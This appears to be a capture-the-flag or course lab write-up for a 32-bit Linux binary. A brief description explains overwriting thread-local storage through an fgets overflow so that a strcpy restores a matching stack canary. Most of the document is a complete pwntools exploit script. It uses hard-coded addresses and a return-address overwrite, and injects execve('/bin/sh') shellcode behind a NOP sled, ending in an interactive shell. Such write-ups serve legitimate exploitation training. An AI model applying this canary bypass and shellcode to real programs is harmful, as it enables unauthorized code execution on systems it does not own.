## Description
The first `fgets` can overwrite the tls data, but i found that overwriting it all would mess up some things later. So I overwrote it with the first value in the tls, which seemed to work. Then, this buffer gets copied back to the stack with strcpy, giving us the chance to set the canary to the previous value. It just took some tweaking to get the offsets correct, but fairly straightforward. 

However, `gsbase` and `fsbase` both return `0x0` in my gdb, so I had to use `tls -p` which worked great. 
## Exploit

```
#!/usr/bin/env python3
from pwn import * 
import sys
context.update(arch='i386', os='linux')
TARGET = '/home/lab04/tls/target'

"""
"""

payload = b'A'*128
payload += p32(0xf7fc2540)
payload += p32(0xdeadbeef)
payload += p32(0xf7fc2540) 
payload += p32(0xffffdfb1) # return address
payload += p32(0xf7fc2540) 

payload += p32(0xf7fc2540) # stack_guard's new and improved value
payload += b'AAAABBBBCCCCDDDD'
pad = b'\x90'*32
shellcode = asm('''
/* execve(path='/bin///sh', argv=['sh'], envp=0) */
/* push '/bin///sh\x00' */
push 0x68
push 0x732f2f2f
push 0x6e69622f
mov ebx, esp
/* push argument array ['sh\x00'] */
/* push 'sh\x00\x00' */
push 0x1010101
xor dword ptr [esp], 0x1016972
xor ecx, ecx
push ecx /* null terminate */
push 4
pop ecx
add ecx, esp
push ecx /* 'sh\x00' */
mov ecx, esp
xor edx, edx
/* call execve() */
push 0x4b /* 0xb */
pop eax
xor eax, 0x40
int 0x80
''')
arguments = [pad + shellcode]
argv = [TARGET] + arguments

# gdb script
gdbscript = '''
init-pwndbg
b *main
c
b *0x804922e
'''

if '-d' in sys.argv:
    p = gdb.debug(argv, env={}, gdbscript=gdbscript)
else:
    p = process(argv, env={})

# send the payload here
p.sendline(payload)
p.interactive()

```
